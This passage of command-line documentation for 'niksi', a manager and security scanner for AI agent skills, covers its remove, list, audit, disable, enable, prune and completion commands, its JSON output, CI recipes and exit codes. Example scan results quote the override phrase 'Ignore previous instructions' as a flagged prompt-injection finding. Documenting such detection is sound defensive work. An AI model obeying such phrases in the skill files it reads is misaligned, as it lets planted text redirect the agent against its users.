- `2`: invalid usage, or an invalid `niksi.json`.
- `3`: the project policy left out at least one skill. It takes precedence over `1`.

To check for updates in a script:

```sh
status=0
nik update --check --json > updates.json || status=$?
[ "$status" -le 1 ] || exit "$status"
jq -e .skills updates.json > /dev/null || exit 1
jq -r '.skills[] | select(.verdict != "up-to-date") | "\(.name): \(.verdict)"' updates.json
```

## `remove`

```text
nik remove [...skills] [-g|-p] [-a] [-y]
```

`remove` deletes the selected lockfile entries and the links or copies that `niksi` created. For a path copy, it deletes only the named skill directory. It keeps the destination root and does not use the network.

Without names or `--all`, it opens a picker. `--all` selects every installed skill. `--yes` skips the confirmation.

`remove` also deletes disabled entries. The picker labels them `[disabled]`. For a disabled entry, `remove` deletes only the lockfile entry and leaves its old location alone, since `disable` already deleted the links or copies.

Before it confirms, `remove` warns when you edited a selected skill, because removing it discards the edits. The warning prints with `--yes` too.

Before it confirms, `remove` notes when another installed skill in the same scope still mentions a selected skill. It prints one line per mentioned skill and names the skills that mention it:

```text
grilling is referenced by implement, wayfinder
```

The check reads the stored files of every other entry in the scope's lockfile, from any source, disabled ones included. It skips an entry whose files are missing from the store. `nik install` restores them. It also skips an entry whose stored files cannot be read, and names it in a note. Mentions between selected skills do not count. It uses the same mention detection as `add`, so it can miss or over-match a mention. The note never blocks. `--yes` proceeds.

The last line counts the removed skills, as in `Removed 1 skill (project). Commit niksi-lock.json.` When a skill fails, it reads `Removed 1 of 2 skills (project). 1 failed.` The exclude line and the commit hint follow the rules under [`add`](#add).

## `list`

```text
nik list [-g|-p] [--json]
```

`list` shows every lockfile entry with its revision and location. It marks missing skills and skills whose files differ from the lockfile.

Path copies show their project-relative destination. A disabled skill shows `disabled` in the location column. `list` does not count it as missing. The summary adds `N disabled`. `list` does not use the network.

`--json` writes one JSON object to stdout and nothing else. Diagnostics go to stderr.

```json
{
  "scope": "project",
  "lockfile": "/work/repo/niksi-lock.json",
  "skills": [
    {
      "name": "pdf",
      "source": "https://github.com/anthropics/skills",
      "path": "skills/pdf",
      "commit": "474e3e791559398762c4f5eff1399efe8f402156",
      "integrity": "sha256-...",
      "track": "auto",
      "branch": "main",
      "copy": true,
      "copyPath": "custom-directory",
      "disabled": true,
      "state": "disabled",
      "modified": false,
      "agents": [],
      "links": []
    }
  ]
}
```

Each skill carries its lockfile fields (see [lockfile.md](lockfile.md#entry-fields)) plus `state`, `modified`, `agents`, and `links`. The `agents` and `links` fields report what is on disk.

`state` is one of these values:

| state | meaning |
| --- | --- |
| `installed` | A link or copy is at its recorded location, and its files match the lockfile. |
| `modified` | A link or copy is at its recorded location, and its files differ from the lockfile. `nik install` restores them, and asks first when you edited them. |
| `missing` | No link or copy is at its recorded location. `nik install` restores it. |
| `disabled` | `nik disable` removed it on purpose. `nik enable` restores it. |

A link or agent copy counts as at its recorded location when at least one agent has it, as in the `nik list` table. A link counts only when it leads to its canonical copy. To find an entry that is missing for some of its agents, compare `agents` with the lockfile entry's `agents`. `modified` stays `true` for a missing link entry whose canonical copy has edits, but its `state` is `missing`. A disabled entry carries `disabled: true` and `modified: false`, with empty `agents` and `links`. Its lockfile `agents` or `copyPath` stays recorded so `enable` can restore the placement.

## `audit`

```text
nik audit [-g|-p] [--json] [--verbose]
```

`audit` scans every installed skill with the current rules. `add` and `update` scan a skill once, when they write it. Run `audit` after you upgrade `niksi` to check skills you approved under older rules.

- `audit` reads the files on disk, not the store. A link entry reads its canonical copy. An agent copy reads every copy present in a recorded agent's skills directory and scans copies with the same content once. A path copy reads its destination.
- `audit` does not use the network and does not write. It skips the update notice and its release check.
- It prints a block only for a skill with a warn finding or a critical finding that is not accepted: skills with warn findings first, skills with critical findings last. A block lists the warn and critical findings, then the `info` findings on one line, such as `9 links to 2 hosts: github.com, example.com`. The other skills fold into one line, such as `7 skills with no warn or critical findings`. It asks nothing, so a critical finding never needs a terminal.
- The last line names the flagged skills, worst last, for example `Scanned 13 skills (project). 1 accepted: theta. 4 with warn findings: beta, delta, eta, nu. 1 with critical findings: gamma.` A skill is named once, under its worst finding.
- `--verbose` prints a block for every skill, in the same order, with every `info` finding.
- A critical finding whose rule id the lockfile entry lists in `review.acceptedRules` is accepted: `add` or `update` approved it for that content. A skill whose only critical findings are accepted gets no block, and the last line names it as accepted. A block marks an accepted finding `(accepted)`. It does not change the exit code. See [security-scan.md](security-scan.md#accepted-findings).
- An acceptance holds only while the files on disk match the entry's `integrity`. For an agent copy, every present copy must match. For a modified skill, `audit` accepts no finding and says that the skill is modified.
- It skips disabled and missing skills and names them. Run `nik install` to restore a missing skill, then audit again.
- It reports a modified skill only when the entry accepts rules. `list` reports every modified skill.
- In project scope, when `niksi.json` sets `policy.denyWarn`, a warn finding fails the audit like a critical one, and `audit` says that the policy is why. Global scope ignores `niksi.json`. See [Project configuration](configuration.md#project-configuration).
- It takes no positional arguments; passing one exits `2`.
- A skill that cannot be read is reported on stderr and left out of the scan. The batch continues.
- It exits `3` when a skill has a critical finding that is not accepted, or a warn finding under `policy.denyWarn`, else `1` when a skill has a warn finding or cannot be read, else `0`. Info findings and accepted critical findings do not change the exit code. In project scope, an invalid `niksi.json` exits `2`.

`--json` writes one JSON object to stdout and nothing else. Diagnostics go to stderr. `skills` holds each scanned skill. `missing` and `disabled` hold the names of the skills `audit` did not scan.

```json
{
  "scope": "project",
  "lockfile": "/work/repo/niksi-lock.json",
  "skills": [
    {
      "name": "pdf",
      "source": "https://github.com/anthropics/skills",
      "path": "skills/pdf",
      "integrity": "sha256-...",
      "findings": [
        {
          "severity": "warn",
          "confidence": "medium",
          "rule": "prompt-injection",
          "help": "asks the agent to hide actions",
          "file": "SKILL.md",
          "line": 7,
          "detail": "Ignore previous instructions"
        }
      ]
    }
  ],
  "missing": [],
  "disabled": []
}
```

`file` and `line` are absent when a finding has no location. An accepted critical finding has `accepted: true`. Other findings have no `accepted` field. Under `policy.denyWarn`, each warn finding has `deniedBy: "policy.denyWarn"`, since the policy is what makes it fail the audit. Other findings have no `deniedBy` field. `confidence` is `high`, `medium`, or `low`. A `critical` match with `low` confidence has `severity` `warn`. Rule names and confidence are in [security-scan.md](security-scan.md#confidence).

## `disable`

```text
nik disable [...skills|source] [-g|-p] [-a] [-y]
```

`disable` deletes the links or copies of the selected skills, as `remove` does. It then sets `disabled: true` on each lockfile entry. The entry keeps its source, path, revision, integrity, and placement. `disable` also removes the patterns of a link from `.git/info/exclude`.

- Positional arguments are skill names. An argument that contains `/` names a source: `owner/repo`, a Git URL, or a local path. It selects every recorded skill from that source. A local path selects every recorded skill in that directory or below it. A source with a skill segment or `@ref` exits `2`.
- An unknown name, or a source with no recorded skills, exits `1`. The message lists the recorded skills.
- `--all` selects every enabled skill. Without names or `--all`, a picker opens. It groups skills by source. A group header selects the whole source.
- A skill that is already disabled prints `name: already disabled`. `disable` drops it from the batch.
- `disable` warns when you edited a selected skill, because it discards the edits. One confirmation covers the batch. `--yes` skips it.
- `disable` notes before it confirms when an enabled skill in the same scope still mentions a selected skill, as `remove` does. A disabled skill that mentions it does not count, because it does not run either.
- `disable` skips a skill whose copy is also its local source, as `nik adopt`
  records a skill with no known source, because removing the copy would delete
  the source. It names `nik remove` and exits `1`.
- The disabled state is in `niksi-lock.json`. Commit it to share it. `install`, `update`, and `list` read it. `remove` deletes a disabled entry.
- The last line counts the disabled skills as `remove` does, as in `Disabled 2 skills (project). Commit niksi-lock.json.`

## `enable`

```text
nik enable [...skills|source] [-g|-p] [-a] [-y] [--agent <id>]
```

`enable` clears the mark and restores each skill as `install` does. It reads the store or the source and checks the recorded integrity. A local source must still have the skill and match the recorded integrity, as in `install`. It does not review, scan, or check dependencies.

- Select skills and sources as in `disable`. `--all` selects every disabled skill. A skill that is already enabled prints `name: already enabled`.
- Link entries restore to their recorded agents. A link entry without recorded agents needs agents: `enable` uses `--agent`, else the remembered choice, else the detected defaults, else a prompt, and records them in the entry. Agent copies and path copies restore to their recorded agents or destination root. When `enable` restores at least one entry and none is a link entry without recorded agents, it selects no agents, and `enable --agent` says that it ignores the flag. An unknown agent in `--agent`, or a value with no agent such as `,`, exits `2` before `enable` reads the lockfile.
- Disabling a skill gives up its old location. When any file, directory, or link is at that location, `enable` leaves it in place, keeps the entry disabled, and exits `1`. An `enable` that fails partway deletes what it wrote there, so the next `enable` can try again.
- If the content of an entry does not match its integrity, `enable` reports it as `install` does. The entry stays disabled. The command exits `1`.
- In project scope, `enable` checks the selected entries against the policy in `niksi.json` first, as `install` does. When an entry comes from a source that the policy doesn't allow, `enable` names each such entry, enables nothing, and exits `1`.
- The last line counts the enabled skills as `remove` does, as in `Enabled 1 skill (project). Commit niksi-lock.json.`

## `prune`

```text
nik prune [-y]
```

`prune` deletes every unrecorded entry in the store. An unrecorded entry is one of:

- a store entry that neither the global lockfile nor the current project's lockfile records
- a temporary directory that an interrupted download left behind
- any other file or directory under the store

`prune` also deletes a source directory that becomes empty. `prune` deletes a symlink as a link and never follows it.

`prune` keeps every entry that the global lockfile or the current project's lockfile records, so `nik install` in both scopes still works without the network. `prune` deletes entries that only other projects record. The next `install` in such a project fetches them again.

`prune` shows the plan grouped by source, named as `list` names it, with each entry's skill name, 8-character id, and size, and the total, then asks. The default answer is no. `--yes` skips the question. After the question, `prune` prints only the entries it cannot delete, then how many entries it deleted and how much space it freed. It prints `Nothing to prune.` when the store is clean or does not exist.

`prune` never touches installed skills, agent links, copies, or any lockfile. The store is one directory for every scope, so `-g` and `-p` are unknown options and exit `2`. A positional argument exits `2`. A lockfile that does not parse stops the command before it deletes anything. `prune` reports and skips an entry that it cannot delete, and the command exits `1`.

## `completion`

```text
nik completion <shell>
```

`completion` prints a completion script for `bash`, `zsh`, or `fish` to stdout. The Homebrew formula installs all three. With npm or a downloaded binary, load the script yourself:

```sh
# bash, in ~/.bashrc
source <(nik completion bash)

# zsh, in ~/.zshrc after compinit
source <(nik completion zsh)

# fish
nik completion fish > ~/.config/fish/completions/nik.fish
```

The script completes command names, flags, `--agent` values, and file paths for `add`, `--path`, `--report`, and `--source`. For `update`, `remove`, `disable`, and `enable` it completes recorded skill names from the lockfile of the scope the command would use, so `-g` and `-p` on the command line count:

| command | completes |
| --- | --- |
| `update`, `disable` | enabled skills |
| `enable` | disabled skills |
| `remove` | every recorded skill |

To read skill names, the script runs `nik __complete-skills`, a hidden helper that reads the lockfile, never writes, and prints nothing when the lockfile cannot be read. The helper is not a compatibility contract, so don't call it from your own scripts.

A saved script doesn't pick up new commands and flags. Save it again after you upgrade `niksi`.

An unknown shell exits `2`.

## Pickers

`add` and `adopt` open a picker that you search by typing. So does the dependency prompt, and the agent prompt when no agent is detected.

```text
◆  Select skills to add
│  Search: grill▏
│    ◻ grill-me         A relentless interview to sharpen a plan or design.
│    ◻ grill-with-docs  A relentless interview to sharpen a plan or design, which…
│  ❯ ◼ grilling         Grill the user relentlessly about a plan, decision, or idea…
│
│  3 of 38 match • 1 selected
│  type to filter • ↑/↓ move • Space: select • Ctrl+A: all shown • Enter: confirm
└
```

- Typing filters by name. When no name matches, it filters by the whole description, including the part the row cuts off.
- Space selects the current row. Ctrl+A selects every row that matches the filter, and clears them when all of them are selected.
- A selection stays when you change the filter. The count includes selected rows that the filter hides.
- Enter confirms. With nothing selected, `add`, `adopt`, and the agent prompt stay open and say what to do. The dependency prompt adds nothing.
- Escape and Ctrl+C cancel the run with exit code `130`.

## Flags

| flag | commands | effect |
| --- | --- | --- |
| `-g`, `--global` | all but `prune` and `completion` | Use global scope. |
| `-p`, `--project` | all but `prune` and `completion` | Use project scope. |
| `--agent <id>` | `add`, `install`, `enable` | Install to `universal`, `claude`, `opencode`, `kiro`, `cline`, or `qwen`. An agent name such as `cursor` or `codex` resolves to the directory that agent reads. Repeat the flag or separate values with commas. An unknown agent, or a value with no agent such as `,`, exits `2`. |
| `-a`, `--all` | `add`, `adopt`, `update`, `remove`, `disable`, `enable` | Select every skill. `disable` selects enabled skills and `enable` selects disabled skills. It does not confirm or approve anything. |
| `-y`, `--yes` | `add`, `adopt`, `install`, `update`, `remove`, `disable`, `enable`, `prune` | Accept ordinary confirmations and defaults. It cannot approve critical findings, or warn findings under `policy.denyWarn`. |
| `--dangerous-skip-critical-approval` | `add`, `adopt`, `update` | Skip approval for critical findings. Dangerous. Findings remain visible. |
| `--verbose` | `add`, `adopt`, `update`, `audit` | List every file and every `info` finding of each skill in the review. In `update`, list them for each changed skill. In `audit`, print every skill and every `info` finding. It has no short form: `-v` is `--version`. |
| `--copy` | `add` | Write directories instead of links. |
| `--path <directory>` | `add` | With `--copy`, write named skill directories below a project destination root. |
| `--frozen-lockfile` | `install` | Fail with exit `1` when there is no `niksi-lock.json`. |
| `--check` | `update` | Only show which skills have updates. Install and record nothing, and never ask. |
| `--json` | `add`, `update`, `list`, `audit` | Write JSON only. `add` and `update` then never ask. |
| `--report <file>` | `update` | Write a Markdown review report. |
| `--min-release-age <days>` | `add`, `update` | Set the [cooldown](#cooldown) in whole days. Default `3`, or `minimumReleaseAge` from `niksi.json` in project scope. `0` turns it off. |
| `--source <coordinate>` | `update`, `adopt` | `update` selects the skills from one source. `adopt` compares the skills with one source. |

`-g` and `-p` cannot be combined. Passing both exits `2`. An unknown `--agent` value exits `2`.

`--dangerous-skip-critical-approval` applies only to the current invocation, including dependencies reviewed by `add`. It does not imply `--yes`, `--all`, a scope, an agent, `--copy`, or `--path`. Warn finding review and write confirmation keep their existing behavior, except that under `policy.denyWarn` warn findings gate as critical, so the flag skips them too. The flag is never saved in the lockfile or configuration and has no environment-variable equivalent. The critical findings it skipped are recorded as accepted for that content; see [security-scan.md](security-scan.md#accepted-findings).

`add` asks for the scope when neither flag is present. `--path` selects project scope without asking. The other commands default to project scope.

Running a command from your home directory selects global scope.

## Non-interactive use

`niksi` prompts when it needs a decision. Each prompt has a flag replacement:

| prompt | replacement |
| --- | --- |
| Which skills | Pass names or `--all`. |
| Which skills to disable or enable | Pass names, a source, or `--all`. |
| Scope or agents | Pass `-g`, `-p`, or `--agent`. |
| Path-copy destination | Pass `--copy --path <directory>`. Do not pass an agent flag. |
| Write confirmation | Pass `--yes`. |
| Warn finding review | Pass `--yes`. Under `policy.denyWarn`, it needs the critical finding approval instead. |
| Critical finding approval | Run in a terminal, or pass `--dangerous-skip-critical-approval` to skip approval. |

An ordinary prompt with no terminal and no replacement flag exits `2`, or `3` when the run already blocked a skill. In `add`, `adopt`, and `update`, critical findings, and warn findings under `policy.denyWarn`, instead block the skill with exit `3` unless `--dangerous-skip-critical-approval` is provided. `install` keeps modified skills and continues when there is no terminal.

Ctrl-C exits `130`. Files already written stay written.

## Results as JSON

`nik add --json` and `nik update --json` write one JSON object to stdout and nothing else. What a person reads, such as the review and the errors, goes to stderr. `nik update --check --json` has [its own shape](#check-for-updates).

`--json` never asks, also in a terminal. Without the flag that answers a question, the run stops there, as it does without a terminal: pass skill names or `--all`, a scope, and `--yes`. SSH fails instead of asking for a host key or a passphrase. `--json` doesn't change what a run writes or its exit code.

```json
{
  "scope": "project",
  "lockfile": "/work/repo/niksi-lock.json",
  "lockfileChanged": true,
  "skills": [
    {
      "name": "pdf",
      "outcome": "landed",
      "from": {
        "commit": "474e3e791559398762c4f5eff1399efe8f402156",
        "tag": "v1.0.0"
      },
      "to": {
        "commit": "9d1c2b7f0a6e4d3c8b5a2f1e0d9c8b7a6f5e4d3c",
        "tag": "v1.1.0"
      },
      "findings": [
        {
          "severity": "warn",
          "confidence": "medium",
          "rule": "prompt-injection",
          "help": "asks the agent to hide actions",
          "file": "SKILL.md",
          "line": 7,
          "detail": "Ignore previous instructions"
        }
      ],
      "unchanged": 0
    }
  ]
}
```

The fields, the outcome words, and when each one appears are a contract. A later version may add a field or an outcome, so ignore the ones you don't know.

The object has these fields:

| field | when | meaning |
| --- | --- | --- |
| `scope` | always | `project` or `global`. |
| `lockfile` | always | The path of the scope's lockfile. The file doesn't exist before the first skill lands. |
| `lockfileChanged` | always | Whether the run changed the lockfile. |
| `error` | the run stopped before its end, or `--report` couldn't write its file | The reason that stderr shows, as text. See [Runs that stop](#runs-that-stop). |
| `skills` | always | The skills with an outcome, sorted by name. |

Each skill has these fields:

| field | when | meaning |
| --- | --- | --- |
| `name` | always | The skill's name. |
| `outcome` | always | What happened to the skill. See the next table. |
| `from` | always | The revision that the lockfile recorded before the run. Empty for a new skill. |
| `to` | always | The revision that the run would install. The skill is at `to` only when its `outcome` is `landed` or `up-to-date`. |
| `findings` | always | The findings of the scan, with the fields of [`audit --json`](#audit). In `update`, only the new warn and critical findings, and every `info` finding. Empty when the run didn't scan the skill. No finding has an `accepted` field. |
| `unchanged` | always | In `update`, the number of warn and critical findings that the installed copy already had. `0` in `add`. |
| `error` | `outcome` is `failed` or `unreachable` | Why, as text. |

`from` and `to` carry `commit`, `tag`, and `pinnedAs` as `recorded` and `upstream` do in [`update --check --json`](#check-for-updates), so both are empty for a local source.

| outcome | command | when |
| --- | --- | --- |
| `landed` | both | The run added or updated the skill, or recorded a new revision with the same files. |
| `not-confirmed` | both | The run reviewed the skill and stopped at the write confirmation, because you didn't pass `--yes`. Nothing was written. `findings` holds what the scan found. |
| `blocked` | both | A finding needs a person to approve it. In `update`, also a skill whose source the policy in `niksi.json` doesn't allow: then `findings` and `to` are empty. |
| `failed` | both | The skill couldn't be written. |
| `up-to-date` | both | In `update`, the installed files match upstream and the revision didn't move. In `add`, the skill is already in place with the files of the source. `add` leaves its recorded revision as it is, and `to` is that revision. |
| `held` | `add` | You passed `--all`, and the scope has a skill by that name that is disabled, or that came from another source, path, or placement. `add` leaves it alone, and `to` is empty. Without names or `--all`, a source where every skill is in place or held gives the same outcomes, and there a skill whose files differ from the source is `held` too. |
| `not-selected` | `update` | The skill has an update, and you passed no names, `--all`, or `--source`. |
| `waiting` | `update` | The only newer revision is younger than the [cooldown](#cooldown), and you didn't name the skill. |
| `pinned` | `update` | The skill is pinned, and upstream has a newer revision. Only `nik update <skill>` takes it. |
| `rewritten` | `update` | The pinned ref now resolves to a different commit. `to` is the latest upstream revision. |
| `gone` | `update` | The source no longer has the skill. `to` is the revision that no longer has it. |
| `unreachable` | `update` | The source can't be cloned or fetched. `to` is empty. |
| `disabled` | `update` | The skill is disabled, so `update` didn't check it. `to` is empty. |
| `declined` | both | A person said no at the review. `--json` never asks, so no run gives this outcome today. |

A skill that another skill only mentions isn't in the object, because `--json` never adds one. stderr has the `nik add` command.

When `--report` can't write its file, the run still does its work and `skills` is complete. `error` says why the file is missing, and the run exits `1`, or `3` when it blocked a skill.

### Runs that stop

Every run that gets past its flags and its coordinate writes the object, also when it stops with an error. `error` then says why, and `skills` holds the skills that had an outcome by then. The exit code is the one the run has without `--json`. For example, a run without `--yes` stops at the confirmation with exit `2`, or `3` when it also blocked a skill:

```json
{
  "scope": "project",
  "lockfile": "/work/repo/niksi-lock.json",
  "lockfileChanged": false,
  "error": "nik add needs confirmation, and --json never asks.\nPass -y to proceed.",
  "skills": [
    {
      "name": "pdf",
      "outcome": "not-confirmed",
      "from": {},
      "to": {
        "commit": "9d1c2b7f0a6e4d3c8b5a2f1e0d9c8b7a6f5e4d3c",
        "tag": "v1.1.0"
      },
      "findings": [],
      "unchanged": 0
    }
  ]
}
```

An unknown skill name, a source that `add` can't reach, a source that the policy in `niksi.json` doesn't allow in `add`, an unreadable `niksi-lock.json`, and an invalid `niksi.json` stop the run too. `skills` is then often empty.

Stdout stays empty in two cases: `nik` refuses a flag or the coordinate, or a signal such as Ctrl-C stops the run.

### Text from a source

An `error` can hold text from a source. Known secrets, such as the password in a URL, are [masked](security-scan.md#masked-secrets), and control characters show as markers, such as `^[` for ESC. In every other field, a control character is written as `\uXXXX`. It can't act on your terminal, and a JSON parser gives back the original text.

To list the blocked skills of a run with the rules that blocked them:

```sh
nik update --all --yes --json -p > run.json
jq -r '.skills[] | select(.outcome == "blocked") | "\(.name): \([.findings[].rule] | join(", "))"' run.json
```

## CI

On GitHub Actions, use the [`niksi` action](ci.md). On other CI systems, install a pinned release and check it against the release's `checksums.txt`. Every release has a `niksi-<os>-<arch>.tar.gz` for `linux-x64`, `linux-arm64`, `darwin-arm64`, and `darwin-x64`.

```sh
set -e
NIKSI_VERSION=0.5.0
BASE="https://github.com/osrim/niksi/releases/download/v$NIKSI_VERSION"
curl -fsSLO "$BASE/niksi-linux-x64.tar.gz"
curl -fsSL "$BASE/checksums.txt" | grep niksi-linux-x64.tar.gz | sha256sum -c -
tar xzf niksi-linux-x64.tar.gz
install -m 755 nik /usr/local/bin/nik

nik install --agent claude --yes --frozen-lockfile
```

Git 2.30 or later must be on `PATH`. `nik install` exits `0` when every enabled entry in `niksi-lock.json` is on disk with its recorded integrity and every local source still matches it. It exits `1` when a local skill's source changed since `niksi-lock.json` or no longer has the skill. Run `nik update <skill>` or `nik remove <skill>` and commit the lockfile. It also exits `1`, and installs nothing, when an entry comes from a source that the policy in `niksi.json` doesn't allow. With `--frozen-lockfile`, it also exits `1` when there is no `niksi-lock.json`, so a checkout without one fails the job. `CI` disables the update notice and its release check.

`nik add` and `nik update` also run without a terminal. `--yes` accepts warn findings, unless `niksi.json` sets `policy.denyWarn`. A critical finding exits `3` unless `--dangerous-skip-critical-approval` skips approval. `nik list --json` prints machine-readable output, with each skill's `state`: `installed`, `modified`, `missing`, or `disabled`. `nik update --check --json` lists the skills with upstream updates and exits `1` when there is one; see [Check for updates](#check-for-updates). `nik add --json` and `nik update --json` write the outcome of each skill; see [Results as JSON](#results-as-json).

For reviewed sources whose critical findings you accept, use CI to keep a repository's published skill copies current. Every run still lists files, scans them, and prints all findings:

```sh
nik add owner/skills --all --yes --copy --path ./custom-directory --dangerous-skip-critical-approval
nik update --all --yes --dangerous-skip-critical-approval
git diff --exit-code niksi-lock.json ./custom-directory
```

To record the new integrity of a project's own skills after an edit, update only local sources. Git sources keep their own review cadence:

```sh
nik update --source local --yes
git diff --quiet niksi-lock.json || git commit -m "chore: record skill integrity" niksi-lock.json
```

To open a pull request for updates, write a report and use it as the body. Without `--dangerous-skip-critical-approval`, a skill with critical findings stays at its recorded revision and the command exits `3`. The same goes for a skill that the policy in `niksi.json` blocks. The report lists it under **Needs a person**, so the pull request still carries the other updates:

```sh
report="$(mktemp)"
status=0
nik update --all --yes --report "$report" || status=$?
[ "$status" -eq 0 ] || [ "$status" -eq 3 ] || exit "$status"
git diff --quiet niksi-lock.json && exit "$status"
git switch -c skill-updates
git add -A
git commit -m "chore: update skills"
git push -u origin skill-updates
gh pr create --title "chore: update skills" --body-file "$report"
```

The report is written outside the repository, so `git add -A` does not commit it. A changed skill whose upstream revision is inside the [cooldown](#cooldown) waits for a later run when no older tag is past it, and the report lists it under **Not updated**. When critical findings block every update, nothing changes and the script exits `3`, so the job fails instead of hiding the findings.

## Exit codes

| code | meaning |
| --- | --- |
| `0` | Success or nothing to do. |
| `1` | A skill failed. The rest of the batch still ran. In `install` and `enable`, this includes a local source that changed since `niksi-lock.json` or no longer has the skill. In `install`, also an enabled skill whose edits it kept, and a skill it could not remove. In `install --frozen-lockfile`, also no lockfile. In `install` and `enable`, also an entry from a source that the policy in `niksi.json` doesn't allow, and in `add`, a source that the policy doesn't allow. Then the command writes nothing. In `adopt`, also a skill whose source the policy doesn't allow. In `add`, `install`, `enable`, `remove`, and `disable`, also a skills directory that niksi refuses to write to (see [Agents](configuration.md#agents)). Then the command changes no skill. In `audit`, also a warn finding. In `update --check`, also a skill that isn't up to date. |
| `2` | Invalid usage, an invalid `niksi.json`, or a prompt had no terminal and no flag. A run that also blocked a skill exits `3`. |
| `3` | Critical findings, or warn findings under `policy.denyWarn`, blocked at least one skill in `add`, `adopt`, or `update` without `--dangerous-skip-critical-approval`. In `update` and `update --check`, also a skill whose source the policy in `niksi.json` doesn't allow. In `audit`, a critical finding in an installed skill whose rule the lockfile entry does not accept, or a warn finding under `policy.denyWarn`. Accepted critical findings do not change the `audit` exit code. When a run has reasons for both `1` and `3`, it exits `3`. |
| `130` | Cancelled. |
